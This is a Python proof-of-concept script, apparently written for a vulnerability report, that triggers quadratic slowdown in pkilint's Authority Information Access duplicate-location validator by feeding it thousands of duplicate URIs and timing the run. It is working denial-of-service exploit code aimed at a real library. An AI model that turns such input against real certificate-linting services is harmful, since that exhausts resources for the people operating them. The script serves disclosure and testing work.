#!/usr/bin/env python3
"""
PoC: algorithmic complexity DoS in duplicate detection.

AuthorityInformationAccessUniqueLocationValidator uses list.count inside a
comprehension, resulting in O(n^2) behavior for large AIA inputs.
"""

import argparse
import time

from pyasn1_alt_modules import rfc5280

from pkilint import document, validation
from pkilint.cabf.serverauth import serverauth_extension


def _build_aia(count: int, dup_mod: int) -> rfc5280.AuthorityInfoAccessSyntax:
    aia = rfc5280.AuthorityInfoAccessSyntax()

    for idx in range(count):
        access_description = rfc5280.AccessDescription()
        access_description.setComponentByName(
            "accessMethod", rfc5280.id_ad_caIssuers
        )

        location = rfc5280.GeneralName()
        location.setComponentByName(
            "uniformResourceIdentifier",
            f"http://example.com/{idx % dup_mod}",
        )
        access_description.setComponentByName("accessLocation", location)
        aia.append(access_description)

    return aia


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Trigger O(n^2) duplicate detection in AIA validator"
    )
    parser.add_argument("--count", type=int, default=3000)
    parser.add_argument(
        "--dup-mod",
        type=int,
        default=2,
        help="Number of unique URIs used for duplicates",
    )
    args = parser.parse_args()

    aia = _build_aia(args.count, args.dup_mod)

    doc = document.Document(
        rfc5280.AuthorityInfoAccessSyntax(),
        "poc",
        b"",
        name="poc",
    )
    node = document.PDUNode(doc, "authorityInfoAccessSyntax", aia, None)

    validator = serverauth_extension.AuthorityInformationAccessUniqueLocationValidator()

    start = time.perf_counter()
    try:
        validator.validate(node)
    except validation.ValidationFindingEncountered:
        # Expected due to duplicates; we only care about runtime.
        pass
    elapsed = time.perf_counter() - start

    print(f"Processed {args.count} AIA entries in {elapsed:.2f}s.")


if __name__ == "__main__":
    main()
